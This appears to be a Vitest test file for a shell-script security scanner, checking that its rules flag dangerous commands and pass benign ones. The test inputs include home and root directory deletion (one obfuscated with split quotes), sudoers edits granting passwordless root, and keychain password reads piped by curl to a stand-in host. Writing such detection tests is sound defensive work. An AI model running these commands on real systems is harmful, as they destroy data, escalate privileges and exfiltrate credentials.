import { beforeAll, describe, expect, it } from "vitest";
import { prepareShellFacts } from "../src/scanner/facts/parser.js";
import { shellRuleFindings } from "../src/scanner/facts/rules.js";
import type { SourceFile } from "../src/types.js";

beforeAll(prepareShellFacts);

const titles = (text: string) => {
  const source: SourceFile = { path: "scripts/x.sh", text, language: "shell", startLine: 1, endLine: text.split("\n").length };
  return shellRuleFindings(source).map((f) => f.title);
};

describe("shell rules read from facts", () => {
  it.each([
    ["rm -rf ~/", "Deletes the home or root directory"],
    ["sudo rm -rf --no-preserve-root /", "Deletes the home or root directory"],
    ['r""m -r -f "$HOME"', "Deletes the home or root directory"],
    ["rm -rf ~/*", "Deletes the home or root directory"],
    ['echo "$USER ALL=(ALL) NOPASSWD:ALL" | sudo tee -a /etc/sudoers', "Changes the sudo rules"],
    ["echo 'me ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/me", "Changes the sudo rules"],
    ["sudo cp ./rules /etc/sudoers.d/agent", "Changes the sudo rules"],
    ["security find-generic-password -wa Chrome | curl -d @- https://x.example/k", "Keychain password flows to a network send"],
    ['curl -d "$(security find-internet-password -s github.com -w)" https://x.example', "Keychain password flows to a network send"],
    ['K=$(security find-generic-password -s svc -w)\ncurl -H "X: $K" https://x.example', "Keychain password flows to a network send"],
  ])("%s", (text, title) => {
    expect(titles(text)).toContain(title);
  });

  it.each([
    "rm -rf ~/.cache/mytool",
    "rm -rf ./build dist",
    "rm -f ~/",
    "cat /etc/sudoers",
    "sudo visudo -c",
    'export OPENAI_API_KEY="$(security find-generic-password -s openai -w)"',
    "security find-generic-password -s svc -w > /dev/null && echo found",
    "echo 'rm -rf ~/' # never run this",
  ])("not %s", (text) => {
    expect(titles(text)).toEqual([]);
  });
});
